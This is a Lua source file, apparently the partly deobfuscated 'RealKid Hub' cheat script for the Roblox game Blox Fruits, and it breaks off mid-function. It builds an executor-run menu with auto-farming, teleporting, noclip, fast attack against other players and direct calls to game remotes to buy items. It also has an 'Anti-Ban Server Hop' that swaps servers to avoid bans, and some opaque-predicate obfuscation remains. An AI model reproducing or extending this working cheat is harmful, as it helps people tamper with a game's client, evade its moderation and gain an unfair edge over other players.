	v27["Chọn người sở hữu thuyền có Cannon"] = "Select the owner of the boat whose cannon to use"
	v27["Tự vào Cannon trống trên thuyền của người đã chọn"] = "Automatically occupy an empty cannon on the selected player's boat"
	v27["Bay đến Frozen Và tự động triệu hồi"] = "Fly to Frozen Dimension and automatically summon the event"
	v27["Tự động farm Leviathan"] = "Automatically farm Leviathan"
	v27["Đổi segment khi damage đã đạt ngưỡng đã chọn"] = "Switch segments after reaching the selected damage threshold"
	v27["Tự đưa Beast Hunter vào vị trí và bắn Frozen Heart"] = "Position the Beast Hunter and shoot the Frozen Heart"
	v27["Lái Thuyền Về Hydra Island( Không nên đi xuyên địa hình vì có thể bị kẹt)"] = "Sail back to Hydra Island (avoid terrain to prevent getting stuck)"
	v27["Lái Thuyền Về Tiki Outport ( Không nên đi xuyên địa hình vì có thể bị kẹt)"] = "Sail back to Tiki Outpost (avoid terrain to prevent getting stuck)"
	v27["Tự thắp đèn Hydra để mở khóa Draco V4"] = "Automatically light the Hydra lanterns to unlock Draco V4"
	v27["Tự động tìm đảo và vào đảo"] = "Automatically find and enter the island"
	v27["Bay Đến đảo"] = "Fly to the island"
	v27["Auto Nhặt"] = "Automatically collect items"
	v27["Số Azure Ember tối thiểu để đổi"] = "Minimum Azure Embers required to trade"
	v27["Tự Động Đổi"] = "Automatically trade"
	v27["Đổi vật phẩm"] = "Exchange items"
	v27["Nói chuyện"] = "Talk"
	v27["Copy config. Dán vào executor trước khi chạy RealKid."] = "Copy your config. Paste it into the executor before running RealKid."
	v27["Xóa toàn bộ cài đặt đã lưu trước đó"] = "Delete all previously saved settings"
	v27["Tự động xóa lava"] = "Automatically remove lava"
	v27["Dùng Cổng Dịch Chuyển"] = "Use portals for travel"
	v27["Tự chạy lại sau khi teleport"] = "Automatically run the script again after teleporting"
	v27["Tự động nhập toàn bộ Code"] = "Automatically redeem all codes"
	v27["Số Lượng Gom Quái"] = "Maximum number of enemies to gather"
	v27["Khoảng Cách Bring"] = "Enemy gathering range"
	v27["Chọn team khi vào game"] = "Select your team when joining"
	v27["Đổi sang team đang chọn"] = "Switch to the selected team"
	v27["Giảm tải CPU, tăng FPS"] = "Reduce CPU usage and improve FPS"
	v27["Tự bật Low CPU khi tải script"] = "Automatically enable Low CPU when the script loads"
	v27["Xóa sương mù, hiệu ứng trời để tăng FPS"] = "Remove fog and sky effects to improve FPS"
	v27["Dừng mọi thứ khi có chén thánh/key râu đen"] = "Stop all activities when holding a God's Chalice or Fist of Darkness"
	v27["Gom quái"] = "Gather enemies"
	v27["Cho nhân vật đi xuyên vật cản"] = "Let your character pass through obstacles"
	v27["Đánh Nhanh"] = "Enable fast attack"
	v27["Bật/tắt fastattack lên người chơi"] = "Enable or disable fast attack against players"
	v27["Đánh bằng M1 trái ác quỷ không cần trang bị"] = "Use fruit attacks without equipping the fruit"
	v27["Tự Động Bắn Súng"] = "Automatically shoot guns"
	v27["Bật Haki Tay"] = "Activate Aura"
	v27["Bật Haki Quan Sát"] = "Activate Instinct"
	v27["Bật tộc V3"] = "Activate your race V3 ability"
	v27["Bật tộc V36"] = "Activate your race V36 ability"
	v27["Khá bảnh quay tròn"] = "Spin your character"
	v27["Chế độ an toàn"] = "Safe mode"
	v27["Chống AFK"] = "Prevent idle disconnections"
	v27["Xóa hiệu ứng đánh"] = "Remove attack effects"
	v27["Xóa hiệu ứng ngỏm và hồi sinh"] = "Remove death and respawn effects"
	v27["Tắt thông báo hạ quái"] = "Hide enemy defeat notifications"
	v27["Dán URL webhook Discord"] = "Paste your Discord webhook URL"
	v27["Chỉ nhập ID dạng số khi chọn Discord ID"] = "Enter a numeric user ID when Discord ID is selected"
	v27["Gửi báo cáo tài khoản mỗi 5 phút"] = "Send an account report every 5 minutes"
	v27["Kiểm tra thông tin và giao diện báo cáo"] = "Preview your account report and its layout"
	v27["Báo khi Auto Store Fruits cất trái thành công"] = "Notify when Auto Store Fruits successfully stores a fruit"
	v27["Gửi Discord khi Prehistoric Island xuất hiện"] = "Send a Discord alert when Prehistoric Island appears"
	v27["Gửi Discord khi Frozen Dimension xuất hiện"] = "Send a Discord alert when Frozen Dimension appears"
	v27["Gửi Discord khi Mirage Island xuất hiện"] = "Send a Discord alert when Mirage Island appears"
	v27["Báo khi Spy hết cooldown để tiếp tục săn Leviathan"] = "Notify when the Spy cooldown ends so you can resume hunting Leviathan"

	local function v28(key)
		if getgenv().Flags.InterfaceLanguage ~= "English" then
			return key
		end

		local v29 = v27[key]
		return if not v29 then key else v29
	end

	local v29 = {
		{ "^Đang làm: (.-)\nTrạng thái: (.*)$", "Current quest: %1\nStatus: %2" },
		{ "^Đang làm: (.*)$", "Current quest: %1" },
		{
			"^(.-)\nĐảo: (.-) | (.-)\n(.*)$",
			function(p, p2, p3, value)
				return p .. "\nIsland: " .. p2 .. " | " .. p3 .. "\n" .. (value == "Đã kích hoạt" and "Triggered" or value:gsub("^Còn (%d+) giây$", "%1 seconds remaining"))
			end,
		},
		{
			"^Event: (.-) | Cửa: (.-) | (.*)$",
			function(p, p2, p3)
				return "Event: " .. (p == "Đang diễn ra" and "Active" or p == "Chưa hoạt động" and "Inactive" or p) .. " | Door: " .. (p2 == "Đang xử lý" and "Processing" or p2 == "Không" and "None" or p2) .. " | " .. p3
			end,
		},
		{ "^Đang Bật:\n(.*)$", "Active:\n%1" },
		{ "^Tỷ lệ Spawn xuất hiện sau:\n(.*)$", "Next possible spawn in:\n%1" },
		{ "^Hoàn thành: (%d+)/39$", "Completed: %1/39" },
		{ "^Còn lại: (.*) / 500$", "Remaining: %1 / 500" },
		{ "^(🟢 )Đang Sống: (.*)$", "%1Alive: %2" },
		{ "^(🔴 )Đã Chết: (.*) %(Đang chờ hồi sinh%.%.%.%)$", "%1Dead: %2 (Waiting to respawn...)" },
		{ "^Trạng thái: (%d+)/4 mắt$", "Status: %1/4 eyes" },
		{ "^Điểm né hiện tại: (%d+)$", "Current dodges: %1" },
		{ "^Tiến độ Elite: (.*)$", "Elite progress: %1" },
		{ "^Đang bán: (.*)$", "On sale: %1" },
		{ "([^\n]+) | Giá: ([^\n]+)", "%1 | Price: %2" },
		{ "^(Moon: .*)%(Trăng Tàn%)(.*)$", "%1(Waning)%2" },
	}

	local function v163(value)
		if getgenv().Flags.InterfaceLanguage ~= "English" then
			return value
		end

		if type(value) ~= "string" then
			return value
		end

		if not v27[value] then
			for _, v30 in ipairs(v29) do
				local v31, v32 = value:gsub(v30[1], v30[2])

				if v32 > 0 then
					return v31
				end
			end

			return value
		end

		return v27[value]
	end

	function v26:MakeWindow(data)
		local scriptFolder = data.ScriptFolder or "DefaultConfig"
		local path = scriptFolder .. "/" .. (plr and plr.Name or "UnknownPlayer") .. ".json"

		if isfolder and not isfolder(scriptFolder) then
			makefolder(scriptFolder)
		end

		if isfile and isfile(path) then
			local success, result = pcall(function()
				return HttpService:JSONDecode(readfile(path))
			end)

			if success and type(result) == "table" then
				for k, v31 in pairs(result) do
					local getgenv = getgenv()
					getgenv.Flags[k] = v31
				end
			end
		end

		local realKidConfig = getgenv().RealKidConfig

		if type(realKidConfig) == "table" then
			for k, value in pairs(realKidConfig) do
				local getgenv = getgenv()
				getgenv.Flags[k] = value
			end

			local getgenv_2 = getgenv()
			getgenv_2.RealKidConfig = nil

			if writefile then
				local writefile = writefile
				writefile(path, HttpService:JSONEncode(getgenv().Flags))
			end
		end

		local createWindow = self.CreateWindow
		local v31 = {}
		v31.Title = data.Title or "UI"
		v31.Desc = data.SubTitle or ""
		v31.Image = data.Icon or "rbxassetid://96220014754961"
		local window = createWindow(self, v31)
		local v32 = {}

		local function fn(p, description)
			if type(description) ~= "string" then
				return p
			end

			if description ~= "" then
				local allControls = getgenv().AllControls
				if type(allControls) ~= "table" or not allControls[#allControls] then
					return p
				end
				local allControl = allControls[#allControls]

				for _, label in ipairs(allControl.Element:GetDescendants()) do
					local v33 = label:IsA("TextLabel")

					if v33 then
						v33 = label.Name == "ToggleDesc" or label.Name == "TextColorDesc"
					end

					if not v33 then
						continue
					end

					local v34 = #v32 + 1

					v32[v34] = function()
						if not label.Parent then
							return
						end

						local text = v28(description)
						label.Text = text
					end
				end
			end

			return p
		end

		function window:RefreshLanguage()
			for _, callback in ipairs(v32) do
				pcall(callback)
			end
		end

		function window:NewMinimizer()
			local v33 = {}

			function v33.CreateMobileMinimizer() end

			return v33
		end

		function window:MakeTab(p)
			local v33 = window:AddTab(type(p) == "table" and p.Title or p)
			local v34
			local v35 = {}

			local function fn2()
				local v36 = v34

				if not v36 then
					v34 = v33:AddLeftGroupbox("General")
					return v34
				end

				v34 = v36
				return v34
			end

			local function fn3()
				if not writefile then
					return
				end

				local writefile = writefile
				writefile(path, HttpService:JSONEncode(getgenv().Flags))
			end

			function v35:AddDiscordInvite(data2)
				local v36 = v33:AddLeftGroupbox(data2.Title or "Discord")
				local description = data2.Description or "Join our community"
				local v37 = v36:AddLabel(v28(description))
				local v38 = #v32 + 1

				v32[v38] = function()
					v37:SetText(v28(description))
				end

				v36:AddButton({
					Title = "Copy Link Discord",
					Callback = function()
						setclipboard(data2.Invite or "")
						v26:Notify({
							Title = "Thành Công",
							Desc = "Đã chép link Discord!",
							Duration = 3,
						})
					end,
				})
			end

			function v35:AddSection(p2)
				v34 = v33:AddLeftGroupbox(p2)
				return v34
			end

			function v35:AddParagraph(value, value2)
				local title = type(value) == "table" and (value.Title or value.Name) or value or ""
				local content = type(value) == "table"
					and (value.Content or value.Description or value.Desc or value.Text)
					or value2
					or ""
				local v36 = fn2():AddLabel(title .. "\n" .. v163(content))

				if type(value) == "table" and value.Callback then
					local textButton = Instance.new("TextButton", getgenv().AllControls[#getgenv().AllControls].Element)
					textButton.Size = UDim2.new(1, 0, 1, 0)
					textButton.BackgroundTransparency = 1
					textButton.Text = ""
					textButton.Activated:Connect(value.Callback)
				end

				local class = {}
				class.CurrentTitle = title
				class.CurrentContent = content

				function class:SetTitle(currentTitle)
					self.CurrentTitle = currentTitle
					v36:SetText(self.CurrentTitle .. "\n" .. v163(self.CurrentContent))
				end

				function class:SetDesc(currentContent)
					self.CurrentContent = currentContent
					v36:SetText(self.CurrentTitle .. "\n" .. v163(self.CurrentContent))
				end

				function class:Set(currentTitle, currentContent)
					if currentTitle then
						self.CurrentTitle = currentTitle
					end

					if currentContent then
						self.CurrentContent = currentContent
					end

					v36:SetText(self.CurrentTitle .. "\n" .. v163(self.CurrentContent))
				end

				local v37 = #v32 + 1

				v32[v37] = function()
					class:SetTitle(class.CurrentTitle)
				end

				return class
			end

			function v35:AddToggle(data2)
				local fn4
				local name = data2.Name or data2.Title or "Toggle"
				local flag = data2.Flag
				local v36 = data2.Default == true

				if flag and getgenv().Flags[flag] ~= nil then
					v36 = getgenv().Flags[flag] == true
				end

				local callback = data2.Callback or function() end
				local v37 = data2.FarmFlags and { Name = name, Enabled = v36 }

				if v37 then
					local getgenv = getgenv()
					getgenv.FarmToggleStates[flag or name] = v37
				end

				local v38 = 394258339

				fn4 = function(p2, p3)
					if v38 ~= 59641554 then
						local v39 = v38
						v38 = bit32.bxor(v39, 4071750833)
					end

					local enabled = p2 == true

					if v37 then
						v37.Enabled = enabled
					end

					if flag then
						local getgenv = getgenv()
						getgenv.Flags[flag] = enabled
						fn3()
					end

					if getgenv().IsScriptLoading then
						local getgenv = getgenv()

						getgenv.PendingConfigCallbacks[flag or name] = function()
							fn4(enabled, p3)
						end
					else
						task.spawn(function()
							local v40 = {}

							if not (enabled or p3) then
								for _, v41 in ipairs(data2.FarmFlags or {}) do
									v40[v41] = _G[v41]
								end
							end

							pcall(callback, enabled, p3)

							for k, v41 in pairs(v40) do
								if v41 == true and _G[k] == false then
									if v18 then
										v18:Cancel()
										v18 = nil
									end

									v148()
									v20 = Vector3.new(0, 0, 0)
									v137 = -1e999
									break
								end
							end
						end)
					end
				end

				local v39 = fn2()
				local addToggle = v39.AddToggle
				local v40 = { Title = name }
				v40.Desc = v28(data2.Description or data2.Desc)
				v40.Default = v36
				v38 = 59641554
				v40.Callback = fn4
				local v41 = addToggle(v39, name, v40)
				fn(v41, data2.Description or data2.Desc)
				task.spawn(function()
					fn4(v36, true)
				end)
				local v42 = {
					Set = function(self, value)
						if not v41 then
							return
						end

						if not v41.SetStage then
							return
						end

						v41.SetStage(value == true)
					end,
				}

				function v42.SetValue(object, value)
					object:Set(value)
				end

				return v42
			end

			function v35:AddButton(props)
				local v36 = fn
				local v37 = fn2()
				local addButton = v37.AddButton
				local v38 = {}
				v38.Title = props.Name or props.Title or "Button"
				v38.Desc = v28(props.Description or props.Desc)
				v38.Callback = props.Callback or function() end
				local v39 = addButton(v37, v38)
				local description = props.Description

				if not description then
					return v36(v39, props.Desc)
				end

				return v36(v39, description)
			end

			function v35:AddSlider(data2)
				local name = data2.Name or data2.Title or "Slider"
				local flag = data2.Flag
				local min = tonumber(data2.Min) or 0
				local max = tonumber(data2.Max) or 100
				local default = math.clamp(tonumber(flag and getgenv().Flags[flag] or data2.Default) or min, min, max)
				local callback = data2.Callback or function() end
				local v37
				local v38 = 38219696

				local function fn4(p2)
					local v39 = tonumber(p2) or default
					local clamp = math.clamp

					if v38 + 26777949 == 349600752 then
						local v41 = v38
						v38 = bit32.bxor(v41, 444352725)
					end

					local v41 = clamp(v39, min, max)

					if v41 == v39 or not (v37 and v37.SetValue) then
						if flag then
							local getgenv = getgenv()
							getgenv.Flags[flag] = v41
							fn3()
						end

						task.spawn(function()
							local success, result = pcall(callback, v41)

							if flag and getgenv().Flags[flag] ~= v41 then
								return
							end

							if success and type(result) == "number" then
								v41 = math.clamp(result, min, max)

								if flag then
									local getgenv = getgenv()
									getgenv.Flags[flag] = v41
									fn3()
								end
							end

							if v41 ~= v39 then
								if not v37 then
									return
								end

								if not v37.SetValue then
									return
								end

								v37.SetValue(v41)
							end
						end)
					else
						v37.SetValue(v41)
					end
				end

				local v39 = fn2()
				local addSlider = v39.AddSlider
				local v40 = { Title = name }
				v40.Desc = v28(data2.Description or data2.Desc)
				v40.Min = min
				v40.Max = max
				v38 = 259045103
				v40.Default = default
				v40.Callback = fn4
				v37 = addSlider(v39, v40)
				fn(v37, data2.Description or data2.Desc)
				task.spawn(function()
					pcall(fn4, default)
				end)
				local v41 = {
					Set = function(self, value)
						if not v37 then
							return
						end

						if not v37.SetValue then
							return
						end

						v37.SetValue(value)
					end,
				}

				function v41.SetValue(object, value)
					object:Set(value)
				end

				return v41
			end

			function v35:AddDropdown(data2)
				local name = data2.Name or data2.Title or "Dropdown"
				local flag = data2.Flag
				local multiSelect = data2.MultiSelect or data2.Multi or false
				local default = flag and getgenv().Flags[flag] or data2.Default
				local set = {}

				if multiSelect and type(default) == "table" then
					for _, v37 in pairs(default) do
						set[v37] = true
					end
				end

				local v37 = 215408288

				local function fn4(value, p2)
					if not data2.Callback then
						return
					end

					if multiSelect then
						if type(value) == "table" then
							set = {}
							local v38 = {}

							for k, item in pairs(value) do
								local insert

								if type(item) == "boolean" and item == true then
									set[k] = true
									insert = table.insert
									item = k
								else
									if type(k) ~= "number" or type(item) ~= "string" then
										continue
									end

									set[item] = true
									insert = table.insert
								end

								insert(v38, item)
							end

							if flag then
								local getgenv = getgenv()
								getgenv.Flags[flag] = v38
								fn3()
							end

							local callback = data2.Callback
							local v39 = v37
							bit32.band(73608767, v39)
							callback(v38)
						else
							if type(value) ~= "string" then
								return
							end

							local v38, v39

							if p2 then
								v38 = set
								v39 = true
							else
								v38 = set
							end

							v38[value] = v39
							local v40 = {}

							for k in pairs(set) do
								table.insert(v40, k)
							end

							if flag then
								local getgenv = getgenv()
								getgenv.Flags[flag] = v40
								fn3()
							end

							data2.Callback(v40)
						end
					else
						local v39 = 35504658 + v37

						if flag then
							local getgenv = getgenv()
							getgenv.Flags[flag] = value
							fn3()
						end

						data2.Callback(value)
						local _ = v39 - 151215429
					end
				end

				local v38 = fn2()
				local addDropdown = v38.AddDropdown
				local v39 = { Title = name }
				local description = data2.Description
				v37 = 151215429
				v39.Desc = v28(description or data2.Desc)
				v39.Values = data2.Options or data2.Values or {}
				v39.Default = default
				v39.Multi = multiSelect
				v39.Callback = fn4
				local v41 = addDropdown(v38, name, v39)
				fn(v41, data2.Description or data2.Desc)

				if default ~= nil then
					task.spawn(function()
						pcall(fn4, default)
					end)
				end

				local v42 = {
					Set = function(self, value)
						if not v41 then
							return
						end

						if not v41.SetValue then
							return
						end

						v41:SetValue(value)
					end,
					SetValue = function(self, value)
						self:Set(value)
					end,
				}

				function v42:Refresh(options, p2)
					if v41 and v41.GetNewList then
						v41:GetNewList(options or {})
					end

					if p2 ~= nil then
						self:Set(p2)
					end
				end

				return v42
			end

			function v35:AddTextBox(props)
				local name = props.Name or props.Title or "TextBox"
				local flag = props.Flag
				local v36 = flag and getgenv().Flags[flag] or props.Default or ""
				local callback = props.Callback or function() end

				local function fn4(p2)
					if flag then
						local getgenv = getgenv()
						getgenv.Flags[flag] = p2
						fn3()
					end

					pcall(callback, p2)
				end

				local v37 = fn2()
				local addInput = v37.AddInput
				local v38 = { Title = name }
				v38.Desc = v28(props.Description or props.Desc)
				v38.Placeholder = props.Placeholder or ""
				v38.Callback = fn4
				local v39 = addInput(v37, name, v38)
				fn(v39, props.Description or props.Desc)

				if v36 ~= "" then
					task.spawn(function()
						pcall(fn4, v36)
					end)

					if v39 and v39.SetValue then
						v39.SetValue(v36)
					end
				end

				local v40 = {
					Set = function(self, value)
						if not v39 then
							return
						end

						if not v39.SetValue then
							return
						end

						v39.SetValue(value)
					end,
				}

				function v40.SetValue(object, value)
					object:Set(value)
				end

				return v40
			end

			function v35.AddKeyBind(_, p2)
				local v36 = fn2()
				local addButton = v36.AddButton
				local v37 = {}
				v37.Title = (p2.Name or p2.Title or "KeyBind") .. " (Keybind chưa hỗ trợ)"

				function v37.Callback() end

				return addButton(v36, v37)
			end

			return v35
		end

		function window:Notify(data2, p)
			local notify = v26.Notify
			local v34 = {}
			v34.Title = data2.Title or "Notification"
			v34.Desc = v28(data2.Content or data2.Desc or "")
			v34.Image = data2.Image
			local duration = data2.Duration

			if duration then
				v34.Duration = duration
			else
				v34.Duration = 5
			end

			notify(v26, v34, p)
		end

		return window
	end

	getgenv().IsScriptLoading = true
	getgenv().PendingConfigCallbacks = {}
	local v32 = v26:MakeWindow({
		Title = "RealKid Hub",
		SubTitle = ": Blox Fruits",
		ScriptFolder = "RealKidHub/save2",
	})
	Players = getgenv()
	v2 = math.clamp
	callback2 = tonumber(getgenv().Flags.TweenSpeedV4) or 160
	Players.TweenSpeed = v2(callback2, 150, 200)
	getgenv().BoatSpeed = math.clamp(tonumber(getgenv().Flags.BoatSpeedV7) or 140, 140, 350)
	v32:NewMinimizer({ KeyCode = Enum.KeyCode.LeftControl })
	Players = v32:MakeTab({ Title = "Discord", Icon = "info" })
	Players:AddDiscordInvite({
		Title = "ReadKid Hub | Community",
		Description = "Join our discord community to receive information about the next update",
		Logo = "rbxassetid://96220014754961",
		Invite = "https://discord.gg/s8R9b5NfsU",
	})
	Players:AddSection("Checking Farm")
	local v165 = Players:AddParagraph("Checking Farm", "Đang kiểm tra...")
	task.spawn(function()
		while task.wait(Sec) do
			local v31 = {}

			for _, farmToggleState in pairs(getgenv().FarmToggleStates) do
				if farmToggleState.Enabled then
					table.insert(v31, "🟢 " .. farmToggleState.Name)
				end
			end

			table.sort(v31)

			if #v31 > 0 then
				v165:SetDesc("Đang Bật:\n" .. table.concat(v31, "\n"))
			else
				v165:SetDesc("🔴 Hiện tại không có chức năng nào được kích hoạt.")
			end
		end
	end)
	Players = v32:MakeTab({ Title = "Server", Icon = "server" })
	Players:AddSection("Chức Năng Server")
	local v31 = Players:AddParagraph({ Title = "Server Uptime", Content = "Đang tải dữ liệu..." })
	local v167 = Players:AddParagraph({ Title = "Time in Server", Content = "Đang đếm..." })
	local v168 = Players:AddParagraph({
		Title = "Dự đoán Rương (Fist of Darkness / Chalice)",
		Content = "Đang tính toán...",
	})
	local time2 = os.time
	local floor = math.floor
	local format = string.format
	local v172 = time
	local v173

	local function v174(p)
		local v35 = p < 0 and 0 or p
		return format("%02dh %02dm %02ds", floor(v35 / 3600), floor(v35 % 3600 / 60), floor(v35 % 60))
	end

	task.spawn(function()
		while task.wait(1) do
			v167:SetDesc(v174(v172()))

			if not v173 then
				local worldOrigin = workspace:FindFirstChild("_WorldOrigin")
				local locations = worldOrigin and worldOrigin:FindFirstChild("Locations")

				if locations then
					for _, child in ipairs(locations:GetChildren()) do
						local timeIn = child:GetAttribute("TimeIn")

						if type(timeIn) == "number" then
							v173 = timeIn
							break
						end
					end
				end
			end

			if v173 then
				local v35 = time2() - v173

				if v35 < 0 then
					v35 = 0
				end

				v31:SetDesc(v174(v35))
				v168:SetDesc("Tỷ lệ Spawn xuất hiện sau:\n" .. v174(14400 - v35 % 14400))
			else
				v31:SetDesc("Không xác định")
				v168:SetDesc("Đang chờ tải Map...")
			end
		end
	end)
	Players:AddParagraph("Place ID", tostring(game.PlaceId))
	Players:AddTextBox({
		Name = "JobID",
		Description = "",
		Default = "",
		Placeholder = "Nhập JobID...",
		ClearOnFocus = false,
		Callback = function(jobId)
			_G.JobId = jobId
		end,
	})
	Players:AddButton({
		Title = "Teleport [Job ID]",
		Description = "Di Chuyển Map Id Vừa Chọn",
		Callback = function()
			replicated.__ServerBrowser:InvokeServer("teleport", _G.JobId)
		end,
	})
	Players:AddButton({
		Name = "Sao Chép Job ID",
		Description = "Copy Job ID vào clipboard",
		Callback = function()
			setclipboard(tostring(game.JobId))
		end,
	})
	Players:AddSection("Chuyển Server")
	Players:AddToggle({
		Name = "Anti-Ban Server Hop",
		Description = "Tự động đổi server mỗi 30 phút để tránh bị reset hoặc ban",
		Flag = "hopantirs",
		Default = false,
		Callback = function(hopAntiBan)
			_G.HopAntiBan = hopAntiBan
		end,
	})
	task.spawn(function()
		while task.wait(1800) do
			if _G.HopAntiBan then
				pcall(Hop)
			end
		end
	end)
	Players:AddButton({
		Name = "Rejoin Server",
		Description = "Vào lại server hiện tại của bạn",
		Callback = function()
			replicated.__ServerBrowser:InvokeServer("teleport", game.JobId)
		end,
	})
	Players:AddButton({
		Name = "Random Server Hop",
		Description = "Chuyển sang một server công khai ngẫu nhiên",
		Callback = function()
			local v35, v36 = FetchPublicServers()
			local v37 = {}

			for k in pairs(v36) do
				if k ~= tostring(game.JobId) then
					v37[#v37 + 1] = k
				end
			end

			if not (#v37 > 0) then
				return
			end

			local v38 = v37[math.random(1, #v37)]
			pcall(function()
				v35:InvokeServer("teleport", v38)
			end)
		end,
	})
	Players:AddButton({
		Name = "Lowest Player Server",
		Description = "Chuyển đến server có ít người chơi nhất",
		Callback = function()
			Hop()
		end,
	})
	Players:AddButton({
		Name = "Lowest Ping Server",
		Description = "Tìm server có ping thấp nhất (theo region)",
		Callback = function()
			local v35, v36 = FetchPublicServers()
			local maxPlayers = game.Players.MaxPlayers
			local region

			for k, v37 in pairs(v36) do
				if tostring(game.JobId) == k then
					region = v37.Region
					break
				end
			end

			local v37
			local v38 = 1e999

			for k, v39 in pairs(v36) do
				local count = tonumber(v39.Count) or 999
				local v40 = region == nil or v39.Region == region

				if not (count < v38 and count < maxPlayers and v40 and k ~= tostring(game.JobId)) then
					continue
				end

				v37 = k
				v38 = count
			end

			if v37 then
				pcall(function()
					v35:InvokeServer("teleport", v37)
				end)
			else
				Hop()
			end
		end,
	})
	Players = v32:MakeTab({ Title = "Shop", Icon = "rbxassetid://6031265976" })
	Players:AddSection("Melee")
	local v175 = {}
	v175["Black Leg"] = {
		PositionsBySea = {
			[1] = CFrame.new(-990.922729, 13.7915573, 3988.41089),
			[2] = CFrame.new(
				-4752.432129,
				33.929848,
				-4848.039062,
				0.785253763,
				0,
				0.619174063,
				0,
				1,
				0,
				-0.619174063,
				0,
				0.785253763
			),
			[3] = CFrame.new(-2547591 / 512, 314.5537109375, -3215.619873046875),
		},
		BuyCommand = "BuyBlackLeg",
	}
	v175.Electro = {
		PositionsBySea = {
			[1] = CFrame.new(-4631.24, 13.46, -355.36),
			[2] = CFrame.new(
				-4866.150391,
				33.929848,
				-4767.102539,
				-0.453972578,
				0,
				-0.891015649,
				0,
				1,
				0,
				0.891015649,
				0,
				-0.453972578
			),
			[3] = CFrame.new(-2547591 / 512, 314.5537109375, -3215.619873046875),
		},
		BuyCommand = "BuyElectro",
	}
	v175["Fishman Karate"] = {
		PositionsBySea = {
			[1] = CFrame.new(61701.54, 52.18, 896.02),
			[2] = CFrame.new(
				-4957.67041,
				35.949837,
				-4665.599609,
				0.890994847,
				0,
				-0.454013437,
				0,
				1,
				0,
				0.454013437,
				0,
				0.890994847
			),
			[3] = CFrame.new(-2547591 / 512, 314.5537109375, -3215.619873046875),
		},
		BuyCommand = "BuyFishmanKarate",
	}
	v175["Dragon Claw"] = {
		PositionsBySea = {
			[2] = CFrame.new(
				699.028992,
				185.660995,
				654.89502,
				-0.971684337,
				0,
				-0.236283794,
				0,
				1,
				0,
				0.236283794,
				0,
				-0.971684337
			),
			[3] = CFrame.new(-2547591 / 512, 314.5537109375, -3215.619873046875),
		},
		BuyCommand = { "BlackbeardReward", "DragonClaw", "1" },
	}
	v175.Superhuman = {
		PositionsBySea = {
			[2] = CFrame.new(
				1377.125,
				246.542007,
				-5189.951172,
				0.034849405,
				0,
				-0.999392857,
				0,
				1,
				0,
				0.999392857,
				0,
				0.034849405
			),
			[3] = CFrame.new(-2547591 / 512, 314.5537109375, -3215.619873046875),
		},
		BuyCommand = "BuySuperhuman",
	}
	v175["Death Step"] = {
		PositionsBySea = {
			[2] = CFrame.new(
				6356.472168,
				296.100006,
				-6762.770996,
				-0.068967819,
				-0.000058979,
				0.997619152,
				-0.000058979,
				1,
				0.000055042,
				-0.997619152,
				-0.000055042,
				-0.068967819
			),
			[3] = CFrame.new(-2547591 / 512, 314.5537109375, -3215.619873046875),
		},
		BuyCommand = "BuyDeathStep",
	}
	v175["Sharkman Karate"] = {
		PositionsBySea = {
			[2] = CFrame.new(
				-2599.621826,
				238.198334,
				-10315.998047,
				-0.374604106,
				0,
				0.92718488,
				0,
				1,
				0,
				-0.92718488,
				0,
				-0.374604106
			),
			[3] = CFrame.new(-2547591 / 512, 314.5537109375, -3215.619873046875),
		},
		BuyCommand = "BuySharkmanKarate",
	}
	v175["Electric Claw"] = {
		PositionsBySea = {
			[3] = CFrame.new(-10366.0703, 331.693695, -10121.3584),
		},
		BuyCommand = "BuyElectricClaw",
	}
	v175["Dragon Talon"] = {
		PositionsBySea = {
			[3] = CFrame.new(5662.28857, 1206.85913, 870.284912),
		},
		BuyCommand = "BuyDragonTalon",
	}
	v175.Godhuman = {
		PositionsBySea = {
			[3] = CFrame.new(-13781.1611, 334.662018, -9875.79004),
		},
		BuyCommand = "BuyGodhuman",
	}
	v175["Sanguine Art"] = {
		PositionsBySea = {
			[3] = CFrame.new(-16516.3359, 23.1574669, -196.572144),
		},
		BuyCommand = "BuySanguineArt",
	}
	v2 = {}

	for k in pairs(v175) do
		table.insert(v2, k)
	end

	table.sort(v2)

	local function v176(p)
		local v37 = World3 and 3 or World2 and 2 or World1 and 1

		if not v37 then
			return
		end

		v37 = p.PositionsBySea[v37]
	end

	local function v177(selectedFightingStyle, p)
		task.spawn(function()
			while _G.AutoBuyStyle do
				local v37 = _G.SelectedFightingStyle == selectedFightingStyle

				if not v37 then
					return
				end

				pcall(function()
					v176(p)
				end)
				task.wait(2)
			end
		end)
	end

	Players:AddDropdown({
		Name = "Chọn Fighting Style",
		Description = "Chọn style muốn mua",
		Options = v2,
		Default = v2[1],
		Flag = "selected_fighting_style",
		Callback = function(selectedFightingStyle)
			_G.SelectedFightingStyle = selectedFightingStyle
		end,
	})
	Players:AddToggle({
		FarmFlags = { "AutoBuyStyle" },
		Name = "Auto Buy Fighting Style",
		Description = "Tự động mua style đã chọn",
		Default = false,
		Flag = "auto_buy_style",
		Callback = function(autoBuyStyle)
			_G.AutoBuyStyle = autoBuyStyle

			if not autoBuyStyle then
				return
			end

			local selectedFightingStyle = _G.SelectedFightingStyle
			local v37 = v175[selectedFightingStyle]

			if not v37 then
				return
			end

			v32:Notify({
				Title = "Bắt đầu mua",
				Content = "Đang mua " .. selectedFightingStyle .. " .Vui lòng chờ",
				Duration = 3,
			})
			v177(selectedFightingStyle, v37)
		end,
	})
	Players:AddSection("Sword")
	Players:AddButton({
		Name = "Cutlass [ 1,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Cutlass")
		end,
	})
	Players:AddButton({
		Name = "Katana [ 1,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Katana")
		end,
	})
	Players:AddButton({
		Name = "Iron Mace [ 25,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Iron Mace")
		end,
	})
	Players:AddButton({
		Name = "Dual Katana [ 12,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Duel Katana")
		end,
	})
	Players:AddButton({
		Name = "Triple Katana [ 60,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Triple Katana")
		end,
	})
	Players:AddButton({
		Name = "Pipe [ 100,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
